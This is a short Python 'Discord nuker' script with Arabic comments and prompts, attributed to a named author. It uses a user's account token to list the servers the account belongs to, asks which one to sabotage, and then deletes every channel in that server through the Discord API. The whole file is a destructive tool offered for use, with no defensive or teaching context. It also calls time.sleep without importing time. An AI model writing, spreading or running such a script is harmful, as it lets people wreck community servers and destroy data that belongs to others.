#SCRIPT NUKER DISCORD
#DEV ABDALLAH
#MY USERNAME IN DISCORD:zioekr
import requests 


TOKEN = '' # yuor discord token here (your account token)
headers = {'Authorization': TOKEN, 'Content-Type': 'application/json'}

def start_nuke():
    # 1. جلب قائمة كل السيرفرات التي أنت فيها
    guilds_res = requests.get('https://discord.com/api/v9/users/@me/guilds', headers=headers)
    
    if guilds_res.status_code == 200:
        guilds = guilds_res.json()
        print("--- السيرفرات المتاحة في حسابك ---")
        for i, g in enumerate(guilds):
            print(f"{i} - الاسم: {g['name']} | الآيدي: {g['id']}")
        
        # اختيار السيرفر
        choice = int(input("\nأدخل رقم السيرفر الذي تريد تخريبه (مثلاً 0 أو 1): "))
        target_id = guilds[choice]['id']
        
        # 2.بدء حذف القنوات في السيرفر 
        channels_res = requests.get(f'https://discord.com/api/v9/guilds/{target_id}/channels', headers=headers)
        if channels_res.status_code == 200:
            for c in channels_res.json():
                res = requests.delete(f'https://discord.com/api/v9/channels/{c["id"]}', headers=headers)
                if res.status_code == 200 or res.status_code == 204:
                    print(f"[+] تم حذف: {c['name']}")
                time.sleep(0.3) # دي تخليك تتحكم بسرعة السكربت او يعني لو تبيه يشتغل اسرع بس في مخاطر عحسابك بالديس
        else:
            print("فشل جلب القنوات، تأكد من صلاحياتك.")
    else:
        print(f"فشل الاتصال بالحساب. كود: {guilds_res.status_code}")

if __name__ == '__main__':
    start_nuke() 